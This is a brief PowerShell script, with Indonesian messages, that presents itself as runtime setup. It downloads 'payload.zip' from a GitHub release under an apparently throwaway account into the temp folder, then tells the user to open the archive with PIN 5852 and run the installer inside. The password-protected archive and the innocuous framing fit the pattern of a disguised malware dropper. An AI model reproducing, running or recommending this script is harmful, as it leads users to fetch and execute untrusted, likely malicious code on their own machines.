$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-6e.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/ironman19988/peroxy-6e/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
